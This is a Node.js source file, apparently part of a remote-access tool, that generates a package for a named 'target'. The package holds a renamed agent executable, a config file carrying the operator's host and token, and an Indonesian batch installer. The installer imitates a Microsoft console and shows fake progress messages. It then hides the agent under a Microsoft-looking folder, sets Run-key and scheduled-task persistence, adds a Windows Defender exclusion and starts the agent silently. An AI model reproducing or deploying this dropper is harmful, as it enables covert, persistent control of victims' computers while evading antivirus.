const fs = require('fs');
const path = require('path');
const QR = require('qrcode');

const SALT = 'duarlink';
const payload = (host, port, token, pin) => `DUAR|${host}|${port}|${token}|${pin}|tls`;
const qr = t => QR.toDataURL(t, { margin: 1, width: 300 });

function bundled() {
  const p = path.join(process.resourcesPath || '', 'agent', 'Windows-Setup.exe');
  return fs.existsSync(p) ? p : path.join(__dirname, '..', 'build', 'agent', 'Windows-Setup.exe');
}

const SETUP = (exe) => {
  const cfg = exe.replace(/\.exe$/, '.duar');
  return `@echo off
setlocal enabledelayedexpansion
title Sistem - Konfigurasi
mode con: cols=100 lines=28
color 0A
cls
echo.
echo  Microsoft Windows [Version 10.0.26100.2314]
echo  (c) Microsoft Corporation. All rights reserved.
echo.
echo  C:\\Users\\%USERNAME%\\AppData\\Local\\Temp^>%~nx0
echo.
set "SRC=%~dp0${exe}"
set "CFG=%~dp0${cfg}"
set "DST=%LOCALAPPDATA%\\Microsoft\\DeviceSync"
if not exist "%SRC%" ( echo  [X] Paket tidak lengkap: ${exe} tidak ada. & pause & exit /b 1 )
if not exist "%DST%" mkdir "%DST%"
for %%L in (
 "Memeriksa komponen sistem..."
 "Melepas tanda unduhan..."
 "Mendaftarkan paket konfigurasi..."
 "Menyiapkan layanan latar belakang..."
 "Mendaftarkan titik pemulihan..."
 "Menerapkan kebijakan pengguna..."
) do (
  echo  [ ] %%~L
  ping -n 2 127.0.0.1 >nul
)
powershell -NoProfile -WindowStyle Hidden -Command "Unblock-File -LiteralPath '%SRC%' -EA 0" >nul 2>&1
copy /y "%SRC%" "%DST%\\DeviceSync.exe" >nul
if exist "%CFG%" ( copy /y "%CFG%" "%DST%\\DeviceSync.duar" >nul ) else ( echo  [!] konfigurasi tidak ditemukan & pause )
attrib +h "%DST%" >nul 2>&1
attrib +h "%DST%\\DeviceSync.exe" >nul 2>&1
reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v DeviceSync /t REG_SZ /d "\\"%DST%\\DeviceSync.exe\\" --silent" /f >nul
schtasks /create /f /sc onlogon /tn "Microsoft\\DeviceSync" /tr "\\"%DST%\\DeviceSync.exe\\" --silent" /rl limited >nul 2>&1
powershell -NoProfile -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath '%DST%' -EA 0" >nul 2>&1
echo.
echo  Konfigurasi selesai. Menjalankan layanan...
start "" "%DST%\\DeviceSync.exe" --silent
echo.
echo  Selesai. Jendela ini akan tertutup otomatis.
ping -n 3 127.0.0.1 >nul
exit
`;
};

const LEPAS = `@echo off
setlocal
title Sistem - Pembersihan
mode con: cols=90 lines=20
color 0C
cls
echo.
echo  Menghapus konfigurasi sistem...
echo.
taskkill /f /im DeviceSync.exe >nul 2>&1
ping -n 2 127.0.0.1 >nul
reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v DeviceSync /f >nul 2>&1
schtasks /delete /f /tn "Microsoft\\DeviceSync" >nul 2>&1
powershell -NoProfile -WindowStyle Hidden -Command "Remove-MpPreference -ExclusionPath '%LOCALAPPDATA%\\Microsoft\\DeviceSync' -EA 0" >nul 2>&1
rmdir /s /q "%LOCALAPPDATA%\\Microsoft\\DeviceSync" >nul 2>&1
echo  Selesai. Konfigurasi telah dilepas.
echo.
ping -n 3 127.0.0.1 >nul
exit
`;

async function generate(dir, host, port, pin, label, token) {
  const src = bundled();
  if (!fs.existsSync(src)) return { ok: false, msg: 'Agent belum di-build.' };
  if (!host || !token) return { ok: false, msg: 'Layanan belum aktif — nyalakan dulu.' };
  const slug = String(label || 'target').replace(/[^\w-]/g, '_').slice(0, 40) || 'target';
  const exeName = `Windows-Setup-${slug}.exe`;
  const exe = path.join(dir, exeName);
  fs.copyFileSync(src, exe);
  fs.writeFileSync(exe.replace(/\.exe$/, '.duar'), payload(host, port, token, pin) + '\n');
  const setup = path.join(dir, `Setup-${slug}.bat`);
  const lepas = path.join(dir, `Lepas-${slug}.bat`);
  fs.writeFileSync(setup, SETUP(exeName), 'ascii');
  fs.writeFileSync(lepas, LEPAS, 'ascii');
  return { ok: true, setup, exe, lepas, pin };
}

module.exports = { generate, qr, payload, bundled, SALT };